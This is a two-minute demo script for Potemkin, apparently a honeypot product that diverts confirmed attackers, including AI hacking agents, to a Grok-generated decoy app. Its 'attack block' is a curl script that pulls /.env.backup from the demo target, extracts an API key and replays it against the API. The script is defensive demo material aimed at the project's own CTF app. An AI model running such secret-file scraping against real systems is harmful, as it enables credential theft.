# Potemkin: 2-minute demo and pitch

The script for the live demo and the backup video: six shots, exactly 2:00. Hungarian director's notes with the same shots and times: [cursor/10-demo.md](../cursor/10-demo.md).

**Status legend.** **VERIFIED** means the step was run on the current code on 2026-12-18 between 13:12 and 13:21 CET on a local build (`LOCAL_ONLY=1 npx vite preview --port 5175`, signing keys and the Daytona key blanked, so nothing reached Fuji or Daytona), and "On screen" is what it printed. **Not run yet** marks a step that needs a completed self-test run on production; none has completed (run 1 at 14:16 CET was refused by the xAI API before its first step, STATUS.md). Never present such a step as live.

Every number on screen comes from a system (D1, the Theater counters, the chain). Never call a recording live. The two quoted sources were opened on 2026-12-18: GTIG [1] and a16z [2] (links at the end).

## Before the demo

1. **Stack.**
   - Production: https://potemkin.shiwa.io (console) and https://potemkin-ctf.shiwa.io (target). Deploys and remote migrations are approved (DECISIONS S15). Smoke at 16:57 CET: `/api/status` 18 of 18 checks ok, target and `/ctf` ("The CTF is not open yet.") load, `/demo` loads, `/mcp` answers 401 without a token.
   - Local fallback (VERIFIED): from `web/`, `LOCAL_ONLY=1 npm run db:migrate:local && LOCAL_ONLY=1 npx vite build && LOCAL_ONLY=1 npx vite preview --port 5175`. Console http://localhost:5175, target http://potemkin-ctf.localhost:5175. It has no Grok binding and no village, so shots 3 and 4 cannot run on it.
2. **Sign in** at `/login` with `CONSOLE_PASSCODE`.
3. **Browser tabs:** (a) the target home page, (b) the Theater `/`, (c) ThreatLedger on Snowtrace: https://testnet.snowtrace.io/address/0x9bDD9d5B5878A140ecA6BC6717E0C3a1f961718E
4. **Terminal**, light profile, large font, three tabs:
   - **harness**: the self-test runner (approved: at most 8 live runs today, only against potemkin-ctf.shiwa.io, in the container). From `attacker/`: `docker build -t potemkin-harness:0.1.0 .` once, then `npm run runner -- --once` (it waits for one "Launch an attacker" from the signed-in console; `attacker/.env` holds `XAI_ATTACKER_API_KEY` and the public `HARNESS_ADDRESS`). Run 1 at 14:16 CET was refused by the xAI API before its first step (STATUS.md). The runner can also use `gpt-oss-120b` on Workers AI through AI Gateway (DECISIONS S27); a live run on it is being started. Until a run completes, use the fallback attack block.
   - **attack**: the attack block below, the fallback client (`T` = the target origin).
   - **agent**: in `web/`, the MCP helper below (`C` = the console origin).
5. **Two to three minutes before you start**, press "Launch an attacker" (or start the runner), so the agent reaches the key during shot 2. Live-run timings (launch to suspect, to confirmed, to village, to drain, to report): **not run yet**.

Attack block (VERIFIED, about 2 s; `RUN` gives each run its own client fingerprint, otherwise a repeat run continues the earlier session):

```bash
RUN=$RANDOM; J=$(mktemp)
c(){ curl -s -b $J -c $J -A "python-requests/2.32.3 run-$RUN" "$@"; }
c -o /dev/null -w '%{http_code} /robots.txt\n' $T/robots.txt
c -o /dev/null -w '%{http_code} /admin-backup/\n' $T/admin-backup/
KEY=$(c $T/.env.backup | grep -o 'acme_live_[a-z2-7]*_[0-9a-f]*' | head -1); echo "stolen key: ${KEY:0:18}…"
c -o /dev/null -w '%{http_code} GET /api/v1/invoices with the stolen key\n' -H "Authorization: Bearer $KEY" $T/api/v1/invoices
```

MCP helper (VERIFIED; the token stays in a shell variable and is never printed):

```bash
TOKEN=$(grep '^FINDINGS_MCP_TOKEN=' .dev.vars | cut -d= -f2- | tr -d '"')
mcp(){ curl -s $C/mcp -H "Authorization: Bearer $TOKEN" -H 'content-type: application/json' \
  -H 'accept: application/json, text/event-stream' -H 'mcp-protocol-version: 2025-06-18' \
  --data "{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"tools/call\",\"params\":{\"name\":\"$1\",\"arguments\":$2}}" \
  | sed -n 's/^data: //p' | jq -r '.result.content[0].text | fromjson'; }
```

## Shots

### 1. 0:00-0:12 · the threat and the target

- **Do:** tab (a), the target home page.
- **On screen (VERIFIED):** "Acme Invoices. Create, send and track invoices for a small team.", "Create an account", "Sign in"; footer "Acme Invoices is a fictional demo for an authorized CTF. Rules: /ctf".
- **Say:** "Last month Google's threat team reported attackers fully automating vulnerability discovery and exploitation, for the first time. Potemkin is the defense: real users get this app, confirmed attackers get a fake."
- **Source:** GTIG, 2026-11-16 [1]: "fully automate vulnerability discovery and exploitation without a human in the loop for the first time".
- **Plan B:** the same page on the local fallback.

### 2. 0:12-0:32 · an agent attacks

- **Do:** the **harness** tab, where the run launched before the demo is streaming. Its real output and timings: **not run yet**.
- **Fallback (VERIFIED):** paste the attack block in the **attack** tab. On screen, in about 2 s:
  ```
  200 /robots.txt
  200 /admin-backup/
  stolen key: acme_live_veupumt5…
  401 GET /api/v1/invoices with the stolen key
  ```
  (the 8-character session tag after `acme_live_` differs per run)
- **Say:** "This is our own AI agent in a container (name the model the run used), pointed only at our own app. It reads robots.txt, opens the folder it was told to avoid, and tries a key from a backup file."
- **Plan B:** the attack block; each run is a new session. With the attack block, say "a scripted client" instead of "our own AI agent": the block is curl, not a model.

### 3. 0:32-0:50 · deterministic confirmation, then the village

- **Do:** tab (b), the Theater; the newest session is selected automatically.
- **On screen (VERIFIED as data from `/api/sessions/<id>`):** harness guess "scripted"; `suspect` after `/admin-backup/` (signals `lure_path`, `script_ua_on_lure`); `confirmed` after the key is used (`honeytoken_used`, "env_api_key used in GET /api/v1/invoices").
- **On screen (not run yet on production):** "Shadow created in Daytona" with the sandbox id, and console screenshots for the layout, need a confirmed self-test session.
- **Say:** "Opening a lure only makes it suspect. Using the stolen key confirms it, and plain code decides that, never a model. From now on it talks to its own copy of the app in a Daytona sandbox."
- **Plan B:** `/sessions/<id>` lists every signal with its rule.

### 4. 0:50-1:10 · Grok writes the decoy

- **Do:** stay on the timeline; point at a page marked "generated now".
- **On screen (not run yet on production):** a request served by the village, then a generated page for a path the decoy did not have. Keeper mode on the deployed build: `KEEPER_MODE=agent`, a bounded Grok tool-loop agent (`807deb2`), with the single-call generator as its fallback.
- **Say:** "Everything it sees now is fake: two thousand made-up customers and a flag made for this one session. Any page it asks for that doesn't exist, Grok writes on the spot."
- **Plan B (VERIFIED file):** the measured run in [cursor/06-village.DONE.md](../cursor/06-village.DONE.md), said as a measurement: assignment 2.9 s cold, 9.0 s from the pool.

### 5. 1:10-1:32 · the wallet is an alarm

- **Do:** the timeline's canary and chain rows, then tab (c), Snowtrace.
- **On screen (not run yet on production):** canary funded, canary drained by the agent's canary-only tool (DECISIONS S16), `ThreatLedger.report`, and the simulated `BountyVault.claim` reverting `ReportedAttacker()`. Fuji transaction hashes (funding, drain, report): not run yet; ThreatLedger has no `Reported` event so far (checked 16:56 CET).
- **Say:** "The fake config holds a testnet wallet key. When the agent drains it, its address lands on a public ledger on Avalanche, and our bounty contract refuses to pay that address."
- **Plan B (VERIFIED):** in `contracts/`, `forge test --match-test 'test_Claim_RevertsForReportedAttacker|testFuzz_Claim_AnyReportedAddressIsRefused'` prints `[PASS] testFuzz_Claim_AnyReportedAddressIsRefused(address,bytes32) (runs: 1000, …)`, `[PASS] test_Claim_RevertsForReportedAttacker()`, `2 tests passed, 0 failed`. If Fuji is slow, show the pending transaction and move on.

### 6. 1:32-2:00 · the finding, and the bill

- **Do:** the **agent** tab:
  ```bash
  mcp list_findings '{"status":"open"}' | jq -r '.findings[] | "\(.id)  \(.severity)  \(.title)"'
  F=<id of the leaked-key finding>
  mcp claim_finding "{\"id\":\"$F\",\"agent\":\"demo-terminal\"}" | jq -r '.finding | "\(.status) by \(.claimedBy)"'
  mcp resolve_finding "{\"id\":\"$F\",\"agent\":\"demo-terminal\",\"summary\":\"The leaked key was a Potemkin honeytoken; no real credential was exposed.\"}" | jq -r '.finding | "\(.status): \(.resolutionSummary)"'
  ```
  Then tab (b), the attacker-cost numbers.
- **On screen (VERIFIED locally):**
  ```
  fnd_4be5ee25fbd82e6501569851  medium  Leaked API key from /.env.backup used on GET /api/v1/invoices
  claimed by demo-terminal
  resolved: The leaked key was a Potemkin honeytoken; no real credential was exposed.
  ```
  (ids differ per run; the finding opened by itself at confirmation). The attacker-cost fields come from `/api/metrics` (D1). A real coding agent claiming a production finding, fixing the repo and resolving it with a pull request URL: not run yet.
- **Say:** "Every confirmed attack becomes a finding that our coding agent claims and resolves over MCP. a16z wrote two days ago that it's on defenders to drive the attacker's cost back up. That's the bill, from the database. That's Potemkin."
- **Source:** a16z, 2026-12-16 [2]: "It's now on defenders to drive that cost back up."
- **Plan B:** `GET /api/findings` and `/api/metrics` in the browser.

## Plan B summary

| If this fails | Then |
|---|---|
| Venue network or production | The local fallback stack, said out loud ("the same build, on my laptop") |
| The agent has not reached the key by shot 2 | The attack block; label any earlier run with its time |
| Daytona slow or down | The measured run in cursor/06-village.DONE.md, said as a measurement |
| Fuji slow | Show the pending transaction; the contract test proves the rule |
| The console does not update | `/sessions/<id>`, `/api/findings` or the MCP terminal |

## Backup video

Record one full real run into `brief/backup/` (gitignored): the smoke run after the 17:35 last deploy or, if time is short, an earlier real run, labeled with its time. Code freeze is ~17:50. Use it only as the last resort and say that it is a recording.

## Sources

1. Google Threat Intelligence Group, "GTIG AI Threat Tracker: Agentic Threat Activity Crosses a Significant Threshold", 2026-11-16, read 2026-12-18. https://cloud.google.com/blog/topics/threat-intelligence/agentic-threat-activity-crosses-a-significant-threshold
2. a16z, "Big Ideas 2027: Part 2", "Making agentic hacking more costly" (Matt Gleason), 2026-12-16, read 2026-12-18. https://a16z.com/newsletter/big-ideas-2027-part-2/
